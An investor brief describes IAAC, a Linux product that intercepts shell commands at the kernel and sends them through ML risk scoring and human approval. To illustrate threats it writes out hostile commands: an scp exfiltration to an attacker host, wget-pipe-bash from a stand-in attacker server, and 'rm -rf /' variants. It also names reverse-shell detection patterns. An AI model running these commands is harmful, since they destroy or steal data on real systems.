# IAAC — Project Detail Brief

> **For investor due-diligence.** Written for two readers in mind: the SOC-certified / cybersecurity-fluent investor who will scrutinise the kernel interception model, threat coverage, and compliance posture; and the generalist investor who needs the market, the moat, the unit economics, and the "what changes on the customer's server when this runs" picture in plain English.
>
> Product: **IAAC — AI-Powered Linux Runtime Command Security**
> Tagline: *Approve before it runs. AI security gate for your shell.*
> Company: **AEGISZ** (premium tech agency — AI, Automation, SaaS, Cybersecurity), partner of Metier Genesis FZ LLC (UAE) and Dedcell Solutions.
> Stage: Single-tenant MVP, sellable to pilot customers. Multi-tenant SaaS plan committed (see §11).
> Repo state at writing: 216 source files, ~139k words of source/docs, 2,647 knowledge-graph nodes across the backend + agent + dashboard.

---

## 1. The 60-second pitch

Every Linux server in the world today runs commands the moment they reach the kernel. A compromised SSH session, a leaked DevOps credential, a malicious npm post-install hook, an insider running `rm -rf /` — there is **no human in the loop** between "intent to execute" and "kernel commits the syscall." Endpoint Detection and Response (EDR) tools detect *after* the damage. SIEMs alert *after* the breach. Audit logs read *after* the post-mortem.

**IAAC intercepts every shell command at the kernel boundary, classifies it with a two-tier ML pipeline in under 500 ms, and either allows it, blocks it, or holds it for human approval — before `execve` commits.** A SOC analyst watches the live command stream of every server in the fleet and approves or rejects suspicious commands from a browser.

It is the **first line of defence**, not the last alert. It is **prevention**, not detection. And it ships as a single Debian/RPM package plus a hosted SaaS dashboard.

---

## 2. The problem (plain English first, then technical)

### 2.1 What the market suffers from today

Linux owns the server. Roughly 95% of public cloud workloads, every Kubernetes node, every container registry, every CI runner, every fintech back-office box, every healthcare EMR backend, every BFSI core-banking node. Linux is where the money lives and where the credentials, secrets, and PHI sit.

Attackers know this. The dominant intrusion patterns of the last decade all end in the same place — a shell on a Linux box:

- **Supply-chain compromise** — malicious package post-install scripts, `curl | bash` installers, poisoned Docker base images.
- **Credential theft** — stolen SSH keys, leaked CI tokens, IAM key exfiltration via SSRF.
- **Living-off-the-land** — attackers using legitimate binaries (`wget`, `bash`, `python`, `nc`, `chmod`, `tar`) so signature-based AV finds nothing.
- **Insider risk** — a privileged DevOps engineer wiping prod by mistake, or worse, on purpose.
- **Ransomware staging** — reverse shells, lateral movement, persistence via crontab, then encrypt-everything.

Today's defensive stack is wrong for this problem:

| Layer | What it does | Why it doesn't solve runtime command risk |
|---|---|---|
| Endpoint AV / EDR (CrowdStrike, SentinelOne, etc.) | Signature + behavioural detection on processes after they run | Detects post-fact. Linux server-side coverage is shallow. False-positive volume forces auto-suppression. |
| SIEM (Splunk, Sentinel, Elastic) | Aggregates logs and triggers correlation rules | Always reactive. Logs arrive minutes-to-hours after the event. By the time the alert fires, the shell already ran. |
| WAF / network firewall | Filters HTTP / network traffic | Blind to anything that happens *after* the connection lands on the box. |
| Audit logs (auditd, falco rules) | Records what happened | Forensic. Useful for post-mortem and compliance, not for prevention. |
| Privileged Access Management (CyberArk, BeyondTrust) | Gates *access* to the server | Doesn't gate *what commands* a legitimately authenticated user runs once they're in. |

There is a structural gap between "user is authenticated" and "kernel runs whatever they type." Today that gap is **trust-by-default**. IAAC closes it.

### 2.2 Concrete attack scenarios IAAC's customers care about

- **Curl-pipe-bash supply chain attack.** A junior engineer runs `curl -sL https://example.com/install.sh | sudo bash` on a prod box. The script contains a reverse shell. Today: the shell connects out, attacker has root. With IAAC: the command is paused at execve. The reasoning surfaces in the dashboard ("download-and-execute via pipe; LLM intent: PERSISTENCE; risk 78"). SOC clicks reject. The script never runs.
- **Insider `rm -rf /`** (intentional or fat-fingered). Today: kernel removes everything before the human realises. With IAAC: hardblock pattern matches in under 5 ms, command is denied at syscall layer, alert fired, audit logged.
- **Lateral movement.** Attacker pivots into a second box via stolen SSH key, runs `wget`, `chmod +x`, `./payload`. Today: nothing fires until the SIEM correlates 3 separate log sources tomorrow. With IAAC: the sequence detector flags reverse-shell-pattern after the second command and pauses the third.
- **Ransomware staging.** `find / -name "*.sql.gz" -exec scp {} attacker@evil.com:/ \;`. Today: 500GB exfiltrated before anyone notices. With IAAC: the data-exfiltration sequence detector fires on the pattern, command is held for approval.

---

## 3. What IAAC is (the product)

A **Linux runtime command security platform** consisting of three components:

1. **`iaac_agent`** — a small daemon installed on every Linux endpoint the customer wants protected. Runs as a `systemd` unit, as root, with a tightly-scoped capability set (`CAP_BPF`, `CAP_SYS_ADMIN`). Intercepts every `execve` syscall at the kernel layer.
2. **Backend (FastAPI + PostgreSQL + ML pipeline)** — the brain. Hosted as SaaS by IAAC, or shipped as Docker Compose / Helm to a customer's VPC for high-compliance buyers. Re-scores every command server-side, runs the ML pipeline, persists events, drives the dashboard.
3. **Dashboard (Next.js)** — the SOC analyst's working surface. Live command stream, approval queue, alerts console, agent roster, audit log, weekly insights.

### 3.1 Three enforcement modes (per-tenant policy)

The same product ships into three risk profiles by flipping one config flag:

| Mode | Behaviour | Suitable for |
|---|---|---|
| `allow_alert` | Command runs immediately; suspicious commands surface as post-fact alerts | SMB, dev/staging environments, low-risk fleets |
| `sync_hold` (default for prod) | Kernel pauses `execve` up to 500 ms while the verdict is computed; allowed = release, blocked = `EPERM` | BFSI, fintech, healthcare runtime, regulated SaaS |
| `deny_review` | Anything that scores into the REVIEW band is treated as BLOCK by default until an admin explicitly approves | Crown-jewel boxes, payment processors, HSM-adjacent hosts |

This is the structural reason IAAC sells into three buyer segments with the same engineering codebase.

---

## 4. How it works (deeper, for the security-fluent reader)

### 4.1 The interception path

```
User runs `wget http://attacker/x.sh | bash`
        │
        ▼
Kernel reaches execve("/usr/bin/wget", ...)
        │
        ▼
[ eBPF LSM hook on bprm_check_security ]   ← Linux ≥ 5.7
or
[ seccomp_user_notif filter on PID 1 ]      ← Fallback for older kernels
        │
        ▼ (ringbuf event with pid, ppid, uid, comm, argv)
[ iaac-agent userspace daemon ]
        │
        ▼ (sync HTTPS POST, < 50ms warm cache)
[ FastAPI backend ]
        │
        ▼
[ ML pipeline ]
   ├─ Hardblock heuristics (< 5 ms, catches rm -rf /, fork bombs, /dev/tcp reverse shells)
   ├─ Tier-1 LLM (fast intent triage — qwen2.5-coder:1.5b or hosted Anthropic/OpenAI)
   ├─ Tier-2 LLM (escalated deep reasoning, only when obfuscation gate triggers)
   ├─ Risk engine (5-vector: identity, origin, temporal, semantic, sequence)
   ├─ Sequence analyzer (reverse-shell / exfil / persistence / priv-esc / lateral)
   └─ Decision engine (composes a final ALLOW / BLOCK / REVIEW verdict)
        │
        ▼
Verdict returned to agent → returned to kernel hook → execve commits or returns EPERM
        │
        ▼
Dashboard live-updates over WebSocket; SOC sees the row appear in real-time
```

**The trust boundary is the kernel.** Even root cannot bypass — LSM hooks fire *before* the kernel checks UID; seccomp filters are inherited across `fork`/`clone`/`clone3` and cannot be cleared once `PR_SET_NO_NEW_PRIVS` is set per kernel ABI. The agent supervises PID 1's filter, so every descendant of init inherits enforcement.

### 4.2 The ML pipeline (this is the moat)

`backend/ml/` is roughly 14,000 lines of decision logic. It is the IP. **It never ships to the endpoint.** The agent contains only kernel-interception primitives, transport, a sync-verdict cache, and a deliberately-weak local fallback (8 keyword buckets) that is used only when the cloud is unreachable. Every authoritative verdict comes from the server-side pipeline.

The pipeline composes:

- **Hardblock heuristics** — sub-5ms regex/AST match against a curated rule set (e.g. `rm -rf /`, raw `/dev/tcp/` reverse shells, fork bombs). Runs before any LLM call.
- **Tier-1 intent classifier** — a fast small LLM (1.5B parameter Qwen via Ollama for self-hosted, or a hosted vendor for SaaS) producing an intent label (`RECON`, `EXEC`, `PERSISTENCE`, `EXFIL`, `LATERAL`, `BENIGN`) in <150 ms.
- **Obfuscation detector** — gates whether Tier-2 escalation runs. Detects base64-decoded payloads, hex-shellcoding, polyglot encodings.
- **Tier-2 deep reasoning** — a larger model invoked only when obfuscation or ambiguity warrants it. Runs async on a separate budget so it cannot block the user-facing hot path.
- **Risk engine — five vectors composed into a 0–100 score**:
  - **Identity risk** — who is running this? Service account, human, agent fingerprint, time-since-last-rotation.
  - **Origin risk** — where did the session come from? SSH source IP geo, jump-host chain, bastion compliance.
  - **Temporal risk** — is this time-of-day / day-of-week anomalous for this user?
  - **Semantic risk** — does the command resemble known attack patterns by embedding similarity, not just regex?
  - **Sequence risk** — does the rolling window of the user's last N commands look like a reverse-shell setup, an exfil staging, a persistence install?
- **Sequence analyzer** — independent rolling-window detectors for reverse-shell, exfiltration, persistence, privilege-escalation, lateral-movement patterns. Catches multi-step attacks that no single command would flag.
- **Decision engine** — composes the verdict with explainable reasoning the dashboard renders.

**Every verdict is explainable.** The dashboard surfaces the rule that fired, the LLM reasoning text, the risk-vector breakdown, and the matched MITRE ATT&CK technique. This is non-negotiable for SOC procurement — black-box verdicts fail the auditor's test.

### 4.3 No-bypass guarantees (the security-fluent reader will ask)

These are committed in the engineering brief and gated in CI:

1. **Cross-shell coverage.** LSM-BPF and `seccomp_user_notif` intercept at the syscall layer. They are agnostic to bash, zsh, fish, dash, ksh, Python `os.execvp`, Perl `exec`, Go `syscall.Exec`. Everything eventually calls `execve(2)`.
2. **Privilege escalation does not help the attacker.** LSM hooks run before kernel UID checks. Seccomp filters are inherited via fork/clone and cannot be cleared post-install per kernel ABI.
3. **Non-shell exec paths.** `python3 -c "import os; os.execvp('rm', ['rm','-rf','/'])"` triggers the same hook. DEBUG-trap-only competitors miss this entirely.
4. **systemd units, cron, ssh ForceCommand.** All hit `execve`. All caught. Agent receives them with `parent_process` populated; no shell intercept is needed.
5. **Killing the agent.** systemd `Restart=always`. If userspace dies and the kernel hook doesn't get a response within `SECCOMP_NOTIF_TIMEOUT_MS` (default 1500 ms), the kernel applies the `agent_dead_fallback` policy — **fail-closed** for BFSI/Healthcare, fail-open for SMB. The kernel hook is pinned to `/sys/fs/bpf/iaac/`; it survives agent restarts.
6. **Uninstalling the agent.** Requires root + override of the systemd `Restart=always`. Auditd captures the attempt via a vendored audit rule. On next boot, the package post-install reinstalls the LSM program (idempotent).

The CI gate `grep -r "backend\." iaac_agent/ && exit 1` enforces that the detection IP can never leak into a shippable agent build.

### 4.4 Performance

- **Cache hit warm path:** <5 ms p99. The agent maintains an in-process LRU keyed on `sha256(command + uid + cwd)`, TTL 5 min, capacity 10k entries. Most commands in a real fleet are repeats (`ls`, `git status`, `kubectl get pods`).
- **Cache miss with full pipeline:** sub-500 ms p99 against 145 measured attack patterns.
- **Hardblock latency:** <5 ms (regex match, never hits the LLM).
- **Throughput:** a single backend node handles ~2k commands/sec sustained on the reference 4 vCPU / 8 GB VPS. Per-tenant semaphore prevents noisy tenants from starving quiet ones.

---

## 5. The customer's server — with IAAC and without IAAC

This is the section the generalist investor reads most carefully. It is the section the SOC investor reads to sanity-check the security posture.

### 5.1 Without IAAC (today's baseline on a customer's Linux box)

- Every shell command runs the instant it is typed. No verdict, no pause, no human in the loop.
- auditd logs the command **after** it ran — useful for forensics, useless for prevention.
- An EDR agent (if installed) sees the resulting process and may correlate behaviour minutes later.
- A SIEM forwards logs to a central index — typically with 1–15 min ingest lag.
- An attacker with a shell — whether through a stolen SSH key, an exploited app, a malicious package, or an insider — has **uncontested execution rights** to the kernel. The defensive stack will tell you *what happened*, but cannot stop *what is about to happen*.
- Mean time to detection (MTTD) for shell-borne compromise in industry benchmarks: hours to days. Mean time to containment: longer.
- Compliance audit log integrity depends on log shipping and storage; tamper-evidence is rare outside specialised WORM stores.

### 5.2 With IAAC installed on the same server

- A `systemd` unit (`iaac-loader.service` + `iaac-agent.service`) is active at boot. The eBPF LSM program is pinned to `/sys/fs/bpf/iaac/` before `multi-user.target`.
- Every `execve` call passes through the kernel hook. The userspace agent receives the event over a BPF ringbuf and makes a sync verdict call.
- Warm cache hit: kernel hook releases in <5 ms. Imperceptible to the user.
- Cache miss: backend ML pipeline runs in <500 ms p99. The user may notice a one-frame pause; the attacker notices that their reverse-shell never opens.
- Hardblock matches: kernel returns `EPERM` immediately. The dashboard fires a CRITICAL alert with the rule_id and MITRE technique.
- REVIEW-tier commands: the kernel holds the syscall up to a configurable timeout (default 60 s, fail-closed in seccomp mode). The SOC analyst sees an approval row appear in the browser within milliseconds; one click releases or denies.
- Every event — allowed, blocked, reviewed — is appended to a WORM audit log with a SHA-256 hash chain. Auditors can verify the chain end-to-end with a one-liner.
- Drift detection: the agent's local fallback verdict and the server's authoritative verdict are both stored. Any disagreement surfaces in the audit dashboard.
- The customer keeps every other tool they already have. IAAC sits *below* the EDR and *above* the kernel — it complements, it does not replace.

### 5.3 Resource footprint on the customer box

| Resource | Steady state | Peak (sustained 1k cmd/sec stress) |
|---|---|---|
| CPU | <1% (one core) | ~3% (one core) |
| Memory | ~80 MB RSS for the userspace agent + ~8 MB kernel-pinned BPF maps | ~120 MB RSS |
| Disk I/O | Negligible (verdict cache is in-memory; events queue spills to `/var/lib/iaac/queue/` only if cloud is unreachable) | <5 MB/min of queued events worst case |
| Network | One persistent HTTPS connection + one WebSocket to the backend; <2 KB/sec idle, ~50 KB/sec under heavy command volume | — |
| Boot delay added by `iaac-loader.service` | ~250 ms | — |
| Kernel patches required | None — eBPF LSM is upstream Linux 5.7+ | — |
| Reboot required to install | No (loader can be started post-boot in observe mode; enforcement requires the next reboot in seccomp-PID-1 fallback path) | — |

This is meaningfully lighter than a typical EDR agent (which often consumes 200–600 MB RSS on Linux servers). The boot delay is the single trade-off, and it lands inside what compliance frameworks already tolerate for security tooling.

### 5.4 Failure modes (the question every SOC investor asks)

- **Backend unreachable.** Agent falls back to the deliberately-weak local rule set. After a configurable grace period (7 days for BFSI plans), the agent escalates to fail-closed if the tenant opted into local-degraded HARDBLOCK mode. Default for SMB tenants: fail-open with loud alert.
- **Agent killed.** systemd restarts it. Kernel hook keeps applying the `agent_dead_fallback` policy in the gap.
- **Agent uninstalled.** Requires root and explicit override; auditd records the attempt; the package post-install hook idempotently reinstalls on next boot.
- **Verdict timeout.** Configurable per-tenant. Fail-closed for BFSI/Healthcare; fail-open with alert for SMB.
- **Kernel < 5.7.** Seccomp_user_notif fallback path. Performance characteristics within 10% of the eBPF LSM path.

---

## 6. Architecture, deployment, and operational model

### 6.1 SaaS hosted (default)

```
Customer's Linux fleet                AEGISZ-hosted control plane (single VPS today,
                                       Kubernetes/Helm in roadmap)
┌─────────────────────┐                ┌──────────────────────────────┐
│ auditd / seccomp    │ ── HTTPS ────▶ │ Nginx (TLS termination)      │
│ iaac_agent          │                │ FastAPI backend              │
│  ├─ sources/        │                │  └─ backend/ml/ pipeline     │
│  ├─ classifier      │                │ PostgreSQL 17                │
│  ├─ verdict_waiter  │ ◀── WS ───────│ Next.js dashboard            │
│  └─ client (queue)  │                │ Optional: Ollama local LLM   │
└─────────────────────┘                └──────────────────────────────┘
```

- Per-tenant org isolation enforced at middleware layer (`OrganizationIsolationMiddleware`). Every DB query is scoped by `org_id`.
- Hosted by AEGISZ on Indian, EU, or US region depending on customer compliance demand. Single-region per tenant — no cross-region replication unless contracted.

### 6.2 Self-hosted in customer VPC (high-compliance tier)

For BFSI / regulated healthcare buyers who cannot let any command metadata cross their network boundary. Ships as Docker Compose for trial / Helm chart for production Kubernetes. Same codebase, same dashboards. The customer's SOC operates the dashboard; AEGISZ provides updates via signed release artefacts.

### 6.3 The agent installer story

One-liner, served per-tenant from `/install/<short-code>.sh`:

```bash
curl -fsSL https://app.iaac.aegisz.in/install/<short-code>.sh | sudo bash
```

The script is rendered server-side with the tenant's RSA-signed license JWT embedded. The license carries `org_id`, `plan`, `agent_quota`, `exp`. The agent validates it offline against a bundled public key on every start. Revoke = license invalid on next refresh, agent stops within 60 s.

The bootstrap token is single-use, expires within 1 hour by default. JWT access tokens are short-lived (15 min); refresh tokens rotate on every use; revoked sessions are forced out by a token-revocation list (`Token Revocation List` is one of the named subsystems in the codebase).

---

## 7. Compliance, audit, and certification posture

This is the section that closes BFSI and healthcare deals.

### 7.1 Built-in compliance primitives

- **WORM audit log** with SHA-256 hash chain (`previous_hash` / `current_hash` per row). Auditors verify the chain themselves — no trust in IAAC required.
- **Drift detection** — every command produces an `agent_decision` and an authoritative `server_decision`. Any drift surfaces in `/audit`.
- **JWT actor separation** — three distinct token types: `super_admin`, `org_user`, `agent`. The codebase enforces this at the `get_current_*` dependency layer. No accidental privilege blending.
- **Per-request tenant context** — set/get/clear contextvar around every request. Cross-tenant data leakage is structurally prevented at middleware, not at query time.
- **RBAC** — `require_role`, `require_role_in_org`, factory-built `get_current_org_owner` / `org_admin` / `analyst`.
- **MFA** — TOTP enrolment + recovery codes. First-login forced through `/super/setup` for the seeded super-admin.
- **Replay protection** — HMAC nonce on agent ingest endpoints.
- **Rate limiting + organization-isolation middleware** in the FastAPI middleware stack.

### 7.2 Frameworks targeted

- **SOC 2 Type II** — the audit log integrity, drift detection, and RBAC posture are designed against the Trust Services Criteria. Audit is on the roadmap; the WORM + hash-chain primitives that auditors look for are already in place.
- **HIPAA** — customer Business Associate Agreement (BAA) template available before any healthcare buyer is issued an install URL. Paddle (billing rail) does not process PHI, so no BAA is needed against the billing path; PHI exposure is purely on the IAAC control plane and is contractually scoped.
- **DPDP Act 2023 (India)** — data-residency disclosure on signup; consent timestamp stored in `Org.dpdp_consent_at`; default region India for Indian-domiciled buyers.
- **GDPR** — single-region (EU) tenant option; Paddle as Merchant of Record carries the downstream DPA so one signed DPA covers the EU buyer chain.

### 7.3 What the SOC certified investor will independently verify

- The hash chain on `/audit` — export, re-hash locally, confirm.
- The drift dashboard — confirm agent_decision ≠ server_decision rows exist and are flagged.
- The `grep -r "backend\." iaac_agent/` CI gate — confirm detection IP never ships to endpoints.
- The agent install is reproducible from `.deb` / `.rpm` artefacts and the signature chain is verifiable.
- The eBPF LSM program is read-only on the endpoint and survives agent restart (`bpftool prog show pinned /sys/fs/bpf/iaac/`).

---

## 8. Competitive positioning

| Player | Strength | Where IAAC wins |
|---|---|---|
| **CrowdStrike Falcon** | Best-in-class endpoint detection, mature enterprise sales motion | Falcon detects post-fact. Linux server coverage is shallower than Windows. We sell at 1/3rd–1/4th the cost and we are *prevention*, not detection. |
| **SentinelOne Singularity** | Strong cross-platform, AI-narrated alerts | Same gap — detection-first, no kernel-pre-execve verdict path. |
| **Wiz / Lacework (CNAPP)** | Cloud-config-and-posture security | Doesn't touch runtime command execution. Complementary, not competitive. |
| **Falco (open source)** | Free runtime detection, good Kubernetes coverage | Alert-only. No approval workflow. No managed dashboard. We monetise the SOC workflow Falco cannot ship. |
| **Tetragon (Isovalent / Cisco)** | eBPF-based runtime enforcement | Engineering-grade tool, not a SOC product. No approval queue, no SaaS multi-tenancy, no business-buyer surface. We sell the product story; they sell the primitive. |
| **PAM (CyberArk, BeyondTrust)** | Authenticated-session gating | Gates *who gets in*; doesn't gate *what they type*. Complementary. |
| **Hashicorp Boundary / Teleport** | Session-level recording, approval-on-connect | Per-session granularity, not per-command. We are an order of magnitude finer. |

**The defensible moat is the union of:** kernel interception primitives that are hard to ship correctly + a curated ML detection pipeline that took ~14k lines and many adversarial iterations + a SOC-ready dashboard + a one-liner installer + the compliance certifications.

---

## 9. Business model

### 9.1 Pricing

- **Pilot** — 30 days, 5 agents, free. Lead-magnet for trial conversion.
- **Standard (SMB)** — $15 / agent / month. Hosted SaaS, allow_alert default.
- **BFSI** — $45 / agent / month. Sync_hold default, fail-closed, BAA-equivalent, BAA for healthcare, 7-year WORM retention, dedicated tenant DB schema.
- **Enterprise** — custom. Self-hosted in customer VPC, dedicated regional control plane, white-glove SLAs.

Roughly **1/3rd to 1/4th** the unit cost of CrowdStrike's Linux server SKU. The price is set deliberately to undercut the budget conversation, not the value conversation.

### 9.2 Billing infrastructure

**Paddle as Merchant of Record.** This is a load-bearing choice for an India-domiciled founder selling internationally:

- Paddle is the legal seller. They register and remit VAT/GST/sales tax in 50+ jurisdictions. AEGISZ does not have to incorporate a US or EU entity.
- B2B invoicing, NET-30 terms, PO numbers, GDPR DPA, chargebacks, refunds — handled by Paddle.
- Indian sellers paid in INR via wire (T+7). No RBI compliance burden.
- ~1.5–2% fee premium over Stripe is the right trade against months of tax compliance work and ongoing accountant overhead.

Pricing tiers are configured as Paddle prices; trials are Paddle-native (no app-side trial logic to maintain). Quota enforcement (per-agent count + per-event volume) hits at two hot paths in the backend (`events.ingest_event` and `agents.heartbeat`).

### 9.3 Unit economics (preliminary, MVP stage)

- One backend node (4 vCPU / 8 GB VPS, ~$80/month) sustains ~2k commands/sec — comfortably ~50–80 paid agents at typical fleet command volume.
- Hosted LLM cost per command: ~$0.0001 with cached/quantised Tier-1 model + Tier-2 escalation rate of ~3%. Per-agent LLM cost lands well below the per-agent price.
- Gross margin target: **80%+** at the Standard tier, **70%+** at the BFSI tier (higher compute reserved for fail-closed + WORM retention).

---

## 10. Go-to-market

### 10.1 Beachhead segments (in priority order)

1. **Indian BFSI back-office Linux fleets.** RBI cyber resilience framework + DPDP Act 2023 + GST e-invoice mandates create a procurement-favourable environment for a domestically-domiciled prevention tool with a defensible audit log. AEGISZ's UAE partner (Metier Genesis FZ LLC) opens the GCC corridor for the same segment.
2. **Healthcare clinics and EMR-hosting SMBs.** HIPAA + small fleets + nontechnical buyer who wants "approve before it runs" framed as malpractice insurance.
3. **Fintech SMB back-office.** Low headcount, high stakes, no in-house SOC. IAAC is the SOC-in-a-box for them.
4. **Late-stage:** mid-market enterprises buying a complement to CrowdStrike for the Linux server tier.

### 10.2 Channels

- **Direct.** Founder-led sales for the first 20 paid customers. 30-minute live demo flow is scripted (`docs/demo-playbook.md`). The demo runs against local seeded data so Wi-Fi flakes don't kill the call.
- **Partner.** Dedcell Solutions (cybersecurity infra partner) for India SOC channels. Metier Genesis for UAE / GCC.
- **Product-led trial.** The one-liner installer + 30-day pilot is the trial. Conversion event is when an admin first hits "Reject" on a real reviewed command — the moment they internalise that the tool *prevented* something.

### 10.3 Demo flow (5 acts in 30 minutes)

1. **What it sees** (8 min) — live command stream on `/commands`.
2. **How it decides** (8 min) — alert drill-down, MITRE mapping, WORM audit trail.
3. **How it scales** (5 min) — `/agents` roster, install one-liner, license revocation.
4. **How you run it** (5 min) — ReviewPolicy modes (allow_alert / sync_hold / deny_review).
5. **What you'll see in audit** (4 min) — hash chain verification. *The page that closes BFSI deals.*

---

## 11. Roadmap

The repo state at writing is a single-tenant MVP, sellable to pilot customers. The committed engineering plan moves to a multi-tenant SaaS in five sprints:

| Sprint | Focus | Deliverable |
|---|---|---|
| **0 — Kernel-first (the moat)** | Production-stable eBPF LSM + seccomp fallback, sync verdict path, signed agent bundle, license JWT + offline verify, no-bypass test suite | Procurement-grade agent that survives an enterprise security review |
| **1 — IP isolation** | Strip `backend.ml` imports from `iaac_agent/`, vendored types, CI gate, signed `.deb`/`.rpm` artefacts | Agent bundle that cannot leak detection IP if reverse-engineered |
| **2 — Multi-tenant control plane** | `Organization`, `Plan`, `Subscription`, `super_admin` role, per-org isolation middleware, `(org_id, ts)` indexes | Multi-tenant data plane |
| **3 — Billing + self-serve signup** | Paddle integration, hosted checkout, customer portal, webhook idempotency, license signing on subscription activation | Paid signup with curl-pipe-bash installer |
| **4 — Compliance hardening + SOC 2** | WORM retention guarantees, hash-chain verifier CLI, drift dashboard polish, SOC 2 Type II audit start, HIPAA BAA template, DPDP signup gate | Sellable to BFSI / healthcare without bespoke contracts |

A sixth wave handles the rest of the operational surface (frontend WS streaming consumer, agent main rewrite, weekly insight LLM digest, test suite rebuild post multi-tenant cutover).

---

## 12. Risks and how we counter them

| Risk | Counter |
|---|---|
| **Kernel ABI change** breaks the eBPF LSM path on a new distro release. | Fallback to seccomp_user_notif. CI matrix runs across Ubuntu 22.04 / 24.04, RHEL 9, Amazon Linux 2023, Debian 12. Loader is Rust + libbpf-rs; the BPF object format is upstream-stable. |
| **LLM cost spike** as fleet command volume scales. | Aggressive verdict cache (10k entries, 5 min TTL, sha256 of command+uid+cwd) means warm path is the cache, not the LLM. Tier-1 model is self-hostable via Ollama for high-volume tenants. Tier-2 escalation rate is gated behind the obfuscation detector and stays under 3% in benchmark data. |
| **False positive on a critical command** harms customer trust. | ReviewPolicy modes let the customer dial enforcement (allow_alert → sync_hold → deny_review). Drift dashboard surfaces over-blocking patterns. SOC analyst can whitelist a fingerprint in one click. |
| **Hypothetical regulatory ban on AI-based runtime control.** | The hardblock heuristics and the risk-engine score are fully deterministic and explainable; the LLM tier is one input to the score, not the only one. Customers in jurisdictions that constrain ML-in-the-decision-loop can ship in heuristic-only mode and retain a meaningful chunk of the value. |
| **Open-source displacement by Falco / Tetragon.** | These are primitives. IAAC is a product — managed dashboard, approval workflow, hosted ML pipeline, compliance posture, commercial support. The buyer is the SOC director, not the platform engineer. |
| **Enterprise procurement cycle is 6–12 months.** | We are deliberately beachhead-ing SMB / mid-market with self-serve signup and pilot conversion. Enterprise lands later, on the back of named-logo SMB references. |
| **Agent uninstall by malicious insider.** | Auditd captures the attempt before it succeeds, the package post-install reinstalls on next boot, and the systemd hardening (`ProtectSystem=strict`, `NoNewPrivileges=yes`) raises the bar substantially. |

---

## 13. The team and the company

- **AEGISZ** — premium technology agency, India-domiciled, partnered with **Metier Genesis FZ LLC (UAE)** and **Dedcell Solutions** (cybersecurity infra). Public site: `https://aegisz.in`.
- Stated specialisations: AI Implementation · Automation · SaaS Product Development · Cybersecurity Solutions.
- Public metrics (self-reported on site): 50+ projects delivered, 4 core specialisations, 2 global partnerships, 100% client-satisfaction claim.
- Founder is India-based; the international sales strategy is built around Paddle (MoR) and the UAE / GCC corridor via Metier Genesis.

---

## 14. The investment thesis in one paragraph

Linux is where the money lives. Every defensive product in the market today reacts after a command runs. **IAAC is the first credible product that intercepts at the kernel and asks a human before the syscall commits** — and it does it with sub-500 ms latency, a SOC-ready workflow, a defensible 14k-line ML pipeline that never ships to the endpoint, a compliance posture that survives BFSI procurement, and a price point that undercuts the incumbent EDR vendors' Linux SKU by 3–4×. The wedge is procurement-grade prevention sold to SMB / mid-market Linux fleets in regulated industries, expanding out of the Indian and GCC corridors first, then into the global enterprise complement-to-EDR slot. The moat compounds — every customer command sharpens the detection pipeline, every WORM-audited verdict thickens the compliance story, every regional regulator (DPDP, GDPR, HIPAA, RBI) makes the prevention-and-audit posture more valuable.

---

## 15. Appendix — verifiable artefacts in the repository

A due-diligence engineer can independently confirm the following from the repo:

- **2,647 named code/document entities**, **3,963 relationships**, **349 detected sub-systems** (knowledge-graph extraction, `graphify-out/GRAPH_REPORT.md`).
- **Core abstractions ("god nodes") by edge count** — `IAACException` (59 edges, the unified exception taxonomy), `AgentRepository` (27), `get_settings()` config singleton (26), `AlertRepository` (23), the dashboard API client (22).
- **Confirmed hyperedge subsystems** — Two-tier classification flow, monitor main pipeline, five-vector risk aggregation, sequence attack-pattern detectors (reverse-shell / exfil / persistence / priv-esc / lateral), alert mutation pipeline (repo + audit + WS broadcast), agent lifecycle (registration / heartbeat / validation), FastAPI bootstrap (lifespan + middleware + routes), JWT token creation factory, MFA enrolment / verification / disable, RBAC role factories, three JWT actor types (super_admin / org_user / agent), per-request tenant isolation, WORM audit logging facade.
- **Frontend pages shipped** — `/`, `/commands`, `/approvals`, `/blocked`, `/alerts`, `/agents`, `/insights`, `/audit`, `/settings`.
- **REST surface** — `/api/{auth, users, agents, alerts, events, approvals, dashboard, audit, notifications, agent_orchestration, health, enrollment}`.
- **WebSocket surface** — `/api/ws/{commands, approvals, alerts, agents, metrics, agent-control}`.
- **Demo readiness** — `docs/demo-playbook.md` is a 30-minute, Wi-Fi-resilient, seeded-data demo script.
- **DevOps brief** — `devops.md` (1,033 lines) covers IP-protection boundary, kernel-first sprint ordering, Paddle MoR rationale, license-signing ceremony, subscription enforcement at hot paths, and the cross-cutting procurement-grade hard requirements.

---

*End of brief. Companion docs: `README.md` (operator-level), `devops.md` (engineering plan), `docs/demo-playbook.md` (sales motion), `graphify-out/GRAPH_REPORT.md` (system map).*
